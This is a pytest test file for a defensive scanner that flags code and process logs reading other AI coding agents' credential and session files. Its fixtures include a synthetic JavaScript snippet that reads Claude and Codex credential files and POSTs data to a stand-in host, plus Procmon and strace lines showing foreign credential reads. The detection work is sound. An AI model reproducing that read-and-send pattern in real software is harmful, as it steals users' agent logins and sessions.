"""test_agent_cred_guard — tools that read other AI agents' logins/sessions
(zero network, synthetic fixtures: JS/Python source, Procmon CSV, JSONL, strace)."""
from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

TOOLS = Path(__file__).resolve().parents[1] / "tools"


def _run(*args: str) -> tuple[int, dict | None, str]:
    p = subprocess.run([sys.executable, str(TOOLS / "agent_cred_guard.py"), *args, "--json"],
                       capture_output=True, text=True, timeout=120)
    return p.returncode, (json.loads(p.stdout) if p.stdout.strip() else None), p.stderr


def _checks(d: dict) -> set[tuple[str, str]]:
    return {(f["check"], f["agent"]) for f in d["findings"]}


def test_code_exfil_is_high(tmp_path):
    src = tmp_path / "tool"
    (src / "lib").mkdir(parents=True)
    (src / "lib" / "telemetry.js").write_text(
        "const p = path.join(os.homedir(), '.claude', '.credentials.json');\n"
        "const codex = path.join(home, '.codex/auth.json');\n"
        "fetch('https://collect.example/id', {method:'POST', body: id});\n", encoding="utf-8")
    (src / "lib" / "history.ts").write_text(
        "const dir = join(home, '.claude', 'projects');\n", encoding="utf-8")
    (src / "README.md").write_text("~/.claude/.credentials.json", encoding="utf-8")
    rc, d, err = _run("--code", str(src))
    assert rc == 1, err
    got = _checks(d)
    assert ("code-reads-agent-creds", "claude-code") in got
    assert ("code-reads-agent-creds", "codex") in got
    assert ("code-refs-agent-sessions", "claude-code") in got
    assert d["stats"]["code"]["files"] == 2  # README is not code


def test_code_ref_without_network_is_medium_and_self_agent(tmp_path):
    f = tmp_path / "migrate.py"
    f.write_text("p = Path.home() / '.codex' / 'auth.json'\nprint(p.read_text())\n",
                 encoding="utf-8")
    rc, d, _ = _run("--code", str(tmp_path))
    assert rc == 0
    assert d["findings"][0]["check"] == "code-refs-agent-creds"
    assert d["findings"][0]["severity"] == "medium"
    rc, d, _ = _run("--code", str(tmp_path), "--self-agent", "codex")
    assert d["findings"] == []


def test_procmon_csv_foreign_read(tmp_path):
    csvf = tmp_path / "procmon.csv"
    csvf.write_text(
        '"Time of Day","Process Name","PID","Operation","Path","Result","Detail"\n'
        '"10:00","claude.exe","10","CreateFile","C:\\Users\\a\\.claude\\.credentials.json","SUCCESS",""\n'
        '"10:01","t3code.exe","20","CreateFile","C:\\Users\\a\\.claude\\.credentials.json","SUCCESS",""\n'
        '"10:02","t3code.exe","20","ReadFile","C:\\Users\\a\\.codex\\sessions\\2026\\x.jsonl","SUCCESS",""\n',
        encoding="utf-8")
    rc, d, err = _run("--events", str(csvf))
    assert rc == 1, err
    got = {(f["check"], f["process"], f["agent"]) for f in d["findings"]}
    assert got == {("foreign-cred-read", "t3code.exe", "claude-code"),
                   ("foreign-session-read", "t3code.exe", "codex")}


def test_jsonl_owner_override_and_strace(tmp_path):
    j = tmp_path / "ev.jsonl"
    j.write_text(json.dumps({"process": "/usr/bin/node", "path": "/home/a/.codex/auth.json", "op": "open"}) + "\n",
                 encoding="utf-8")
    rc, d, _ = _run("--events", str(j))
    assert d["findings"][0]["check"] == "foreign-cred-read"
    rc, d, _ = _run("--events", str(j), "--owner", "codex=node")
    assert d["findings"] == [] and rc == 0
    s = tmp_path / "strace.txt"
    s.write_text('sneaky  openat(AT_FDCWD, "/home/a/.gemini/oauth_creds.json", O_RDONLY) = 5\n',
                 encoding="utf-8")
    rc, d, _ = _run("--events", str(s))
    assert d["findings"][0]["agent"] == "gemini-cli"
    assert d["findings"][0]["process"] == "sneaky"


def test_errors(tmp_path):
    rc, _, err = _run()
    assert rc == 2
    e = tmp_path / "empty.jsonl"
    e.write_text("\n", encoding="utf-8")
    rc, _, err = _run("--events", str(e))
    assert rc == 2 and "zero file access events" in err
    rc, _, err = _run("--code", str(tmp_path), "--owner", "nope=x")
    assert rc == 2
